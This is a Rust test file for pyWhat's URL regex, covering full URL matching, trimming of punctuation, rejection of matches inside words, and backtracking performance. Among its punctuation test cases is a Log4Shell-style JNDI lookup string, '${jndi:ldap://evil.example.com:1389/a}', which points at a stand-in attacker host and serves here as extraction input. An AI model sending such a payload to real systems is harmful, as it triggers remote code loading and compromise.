//! The URL regex, like tests/test_url.py: whole URLs, without the punctuation around them,
//! and not in the middle of a word, in boundaryless mode.

mod common;

use common::Mode::Boundaryless;
use common::{assert_fast, identifier, matched};
use pywhat::Filter;

const URL: &str = "Uniform Resource Locator (URL)";

fn urls(text: &str) -> Vec<String> {
    matched(&identifier(Filter::default()), text, URL)
}

#[test]
fn url_is_fully_matched() {
    let cases: &[&str] = &[
        "google.com/help",
        "https://www.google.com",
        "https://google.co.uk/search?q=a",
        "https://github.com/bee-san/pyWhat/issues/117#issuecomment-881348890",
        "https://example.com:8/x",
        "https://user@bitbucket.org/team/repo.git",
        "https://deploy-bot:s3cr3t_t0ken@github.com/org/repo.git",
        "https://user:pass@10.0.0.1:8080/admin",
        "http://10.1.1.1.nip.io/",
        "https://xn--d1acufc.xn--80aaxitdbjk.xn--p1ai/",
        "https://example.com/?a[]=1&a[]=2",
        "https://example.com/?filter[name]=x&page[size]=10",
        "https://api.github.com/repos/{owner}/{repo}",
        "https://example.com/api/${id}",
        "https://en.wikipedia.org/wiki/Swiss_cheese_(North_America)#Production",
        "https://en.wikipedia.org/wiki/Ender's_Game",
        "https://de.wikipedia.org/wiki/Köln",
        "https://ja.wikipedia.org/wiki/東京都",
        "https://www.google.com/maps/@51.5,-0.12,15z",
        "https://example.com/#!/route",
        "http://d.com/#@.s?h/",
        "https://example.com/?token=abc==",
        "https://hi.wikipedia.org/wiki/भारत",
        "https://ta.wikipedia.org/wiki/தமிழ்",
        "https://th.wikipedia.org/wiki/กรุงเทพ",
        "https://en.wikipedia.org/wiki/Mexican–American_War",
        "https://ca.wikipedia.org/wiki/Paral·lel",
        "https://ja.wikipedia.org/wiki/ニューヨーク・タイムズ",
        "https://fa.wikipedia.org/wiki/می\u{200c}خواهم",
        "https://example.com/❤️",
        "https://emojipedia.org/😀/",
        "https://example.com/price?amount=5€",
        "https://finance.yahoo.com/quote/^GSPC",
        "https://en.wikipedia.org/wiki/Foo_(bar_(baz))",
        "http://foo.com/unicode_(✪)_in_parens",
        "https://müller.de/",
        "https://bücher.example.com/katalog",
        "http://папироска.рф",
        "https://例え.jp/",
        "https://مثال.مصر/",
        "http://☺.damowmow.com/",
        "http://⌘.ws",
        "http://-.~_!$&'()*+,;=:%40:80%2f::::::@example.com",
        "https://user:p@ss@example.com/",
        "http://[::1]/",
        "http://[::1]:8080/path",
        "https://[2001:db8:85a3:8d3:1319:8a2e:370:7348]:443/",
        "http://[fe80::1%25eth0]/",
        "http://[::ffff:192.0.2.128]/",
        "http://localhost",
        "http://localhost:8000/admin",
        "https://localhost:3000/api/v1?x=1",
        "ws://example.com/socket",
        "wss://stream.binance.com:9443/ws/btcusdt@trade",
        "ftps://ftp.example.com/pub/",
        "sftp://user@example.com/path",
        "ssh://git@github.com:22/org/repo.git",
        "git://git.kernel.org/pub/scm/git/git.git",
        "git+ssh://git@github.com/org/repo.git",
        "svn+ssh://svn.example.com/repo/trunk",
        "rtsp://admin:admin@192.168.1.64:554/stream1",
        "rtmp://live.example.com/app/stream",
        "ldap://ldap.example.com/dc=example,dc=com",
        "smb://fileserver.example.com/share",
        "ircs://irc.libera.chat:6697/#pytest",
        "mongodb+srv://user:pass@cluster0.example.net/db?retryWrites=true",
        "postgresql://user:secret@db.example.com:5432/app",
        "mysql://root@127.0.0.1:3306/test",
        "rediss://default:pass@cache.example.com:6380/0",
        "amqps://user:pass@broker.example.com/vhost",
    ];
    for &url in cases {
        assert_eq!(urls(&format!("Visit {url} today")), [url]);
    }
}

#[test]
fn url_with_longest_tld_is_matched() {
    assert_eq!(
        urls("google.co google.com google.coffee"),
        ["google.co", "google.com", "google.coffee"]
    );
}

#[test]
fn url_does_not_include_surrounding_punctuation() {
    let cases: &[(&str, &[&str])] = &[
        (
            "Go to https://example.com/path.",
            &["https://example.com/path"],
        ),
        ("Go to https://example.com.", &["https://example.com"]),
        (
            "Is it https://example.com/?q=1?",
            &["https://example.com/?q=1"],
        ),
        (
            "Did you see https://example.com/?",
            &["https://example.com/"],
        ),
        (
            "Visit https://www.google.com:443/search?q=hello!",
            &["https://www.google.com:443/search?q=hello"],
        ),
        (
            "URL: https://example.com/a/b/c/: done",
            &["https://example.com/a/b/c/"],
        ),
        ("https://example.com/a...", &["https://example.com/a"]),
        ("url=https://example.com/a;", &["https://example.com/a"]),
        (
            "(see https://example.com/path)",
            &["https://example.com/path"],
        ),
        ("[link](https://example.com/a)", &["https://example.com/a"]),
        (
            "[x](https://en.wikipedia.org/wiki/Swiss_cheese_(North_America))",
            &["https://en.wikipedia.org/wiki/Swiss_cheese_(North_America)"],
        ),
        (
            "[url=https://example.com/a]x[/url]",
            &["https://example.com/a"],
        ),
        (
            "background: url(https://example.com/a.png);",
            &["https://example.com/a.png"],
        ),
        ("<https://example.com/a>", &["https://example.com/a"]),
        (
            "<a href=\"https://example.com?q=1\">x</a>",
            &["https://example.com?q=1"],
        ),
        (
            "{\"url\":\"https://example.com/a\",\"b\":1}",
            &["https://example.com/a"],
        ),
        (
            "requests.get('https://example.com/a')",
            &["https://example.com/a"],
        ),
        (
            "fetch(`https://example.com/api/${id}`)",
            &["https://example.com/api/${id}"],
        ),
        ("“https://example.com/a”", &["https://example.com/a"]),
        (
            "'https://example.com/a', 'https://example.org/b'",
            &["https://example.com/a", "https://example.org/b"],
        ),
        (
            "https://example.com/a, https://example.org/b",
            &["https://example.com/a", "https://example.org/b"],
        ),
        ("«https://example.com/a»", &["https://example.com/a"]),
        ("„https://example.com/a“", &["https://example.com/a"]),
        ("Siehe https://example.com/a…", &["https://example.com/a"]),
        (
            "https://example.com/a—see above",
            &["https://example.com/a"],
        ),
        (
            "زوروا https://example.com/ar، ثم",
            &["https://example.com/ar"],
        ),
        (
            "देखें https://hi.wikipedia.org/wiki/भारत।",
            &["https://hi.wikipedia.org/wiki/भारत"],
        ),
        ("请访问https://example.com。", &["https://example.com"]),
        ("请访问example.com获取", &["example.com"]),
        (
            "詳しくは「https://example.com/a」",
            &["https://example.com/a"],
        ),
        (
            "访问（https://example.com/a）。",
            &["https://example.com/a"],
        ),
        ("访问【https://example.com/a】", &["https://example.com/a"]),
        (
            "https://example.com/a\u{200b} next",
            &["https://example.com/a"],
        ),
        (
            "\u{200f}https://example.com/a\u{200f}",
            &["https://example.com/a"],
        ),
        (
            "|https://example.com/a|https://example.org/b|",
            &["https://example.com/a", "https://example.org/b"],
        ),
        ("`https://example.com/a`", &["https://example.com/a"]),
        ("Open http://localhost.", &["http://localhost"]),
        ("Is http://[::1]:8080/ up?", &["http://[::1]:8080/"]),
        ("Phttp://evil.example.com/x", &["http://evil.example.com/x"]),
        (
            "${jndi:ldap://evil.example.com:1389/a}",
            &["ldap://evil.example.com:1389/a"],
        ),
        (
            "Siehe müller.de und bücher.example.com.",
            &["müller.de", "bücher.example.com"],
        ),
        ("папироска.рф", &["папироска.рф"]),
    ];
    for &(text, expected) in cases {
        assert_eq!(urls(text), expected, "{text}");
    }
}

#[test]
fn url_is_not_matched_in_the_middle_of_a_word() {
    let cases: &[&str] = &[
        "tryhackme.comm",
        "https://example.comfoo",
        "x = self.items[0]",
        "df.to_csv(path)",
        "response.status_code",
        "org.apache.commons.lang3.builder.ToStringBuilder.reflectionToString",
        "www.google.com.invalid",
        "com.google.android.gms",
        "libglib-2.0.so.0",
        "язык.русский",
        "http://1.1.1.1.1",
        "http://10.0.0.256/",
        "http://1.2.3.4abc",
        "http://[::1",
        "http://[1:2:3:4:5:6:7:8:9]/",
        "http://[:::1]/",
        "http://localhostx/",
        "http://localhost.localdomain/",
        "localhost:8000",
    ];
    for &text in cases {
        assert!(urls(text).is_empty(), "{text}");
    }
}

#[test]
fn url_regex_does_not_backtrack_catastrophically() {
    for (id, text) in [
        ("long word", "a".repeat(50000)),
        (
            "long hex string",
            format!("0x{}", "6080604052".repeat(5000)),
        ),
        (
            "scheme and long word",
            format!("http://{}", "a".repeat(50000)),
        ),
        ("long dotted name", "a.".repeat(2000)),
        ("repeated punycode prefix", "xn--".repeat(12500)),
        (
            "trailing dots",
            format!("https://example.com/a{}", ".".repeat(50000)),
        ),
        (
            "unclosed bracket",
            format!("https://example.com/({}", "a".repeat(50000)),
        ),
        (
            "nested brackets",
            format!("https://example.com/{}", "((a".repeat(20000)),
        ),
        ("many at signs", format!("https://{}", "a@".repeat(25000))),
        (
            "dotted user names",
            format!("https://{}", "a.a@".repeat(10000)),
        ),
        (
            "long IPv6 address",
            format!("https://[{}", "1:".repeat(20000)),
        ),
        ("long Chinese text", "\u{4e2d}".repeat(50000)),
        ("long dotted non-ASCII name", "m\u{fc}ller.".repeat(5000)),
        (
            "scheme and long Chinese text",
            format!("https://{}", "\u{4e2d}".repeat(50000)),
        ),
    ] {
        assert_fast(&[URL], &[Boundaryless], id, &text);
    }
}

/// The links that have their own regex (network.json, social.json) are still URLs: the URL
/// regex matches them whole, next to the specific regex.
#[test]
fn links_with_their_own_regex_are_still_urls() {
    let cases: &[(&str, &str)] = &[
        ("WebSocket URL", "wss://stream.example.com/v1/socket"),
        (
            "Spotify URL",
            "https://open.spotify.com/track/0123456789ABCDEFabcdef",
        ),
        ("Twitch URL", "https://www.twitch.tv/videos/2012345678"),
        (
            "Reddit Post URL",
            "https://www.reddit.com/r/rust/comments/1abc2de/a_title/",
        ),
        (
            "X Post URL",
            "https://x.com/ExampleUser/status/1870000000000000001",
        ),
        ("Vimeo Video URL", "https://vimeo.com/123456789"),
        (
            "Apple App Store URL",
            "https://apps.apple.com/us/app/example-app/id1234567890",
        ),
        ("Google Meet URL", "https://meet.google.com/abc-mnop-xyz"),
        (
            "Zoom Meeting URL",
            "https://us02web.zoom.us/j/81234567890?pwd=abcdef",
        ),
    ];
    let identifier = identifier(Filter::default());
    for &(name, link) in cases {
        let text = format!("Visit {link} today");
        assert_eq!(matched(&identifier, &text, URL), [link], "{name}");
        assert_eq!(matched(&identifier, &text, name), [link], "{name}");
    }
}
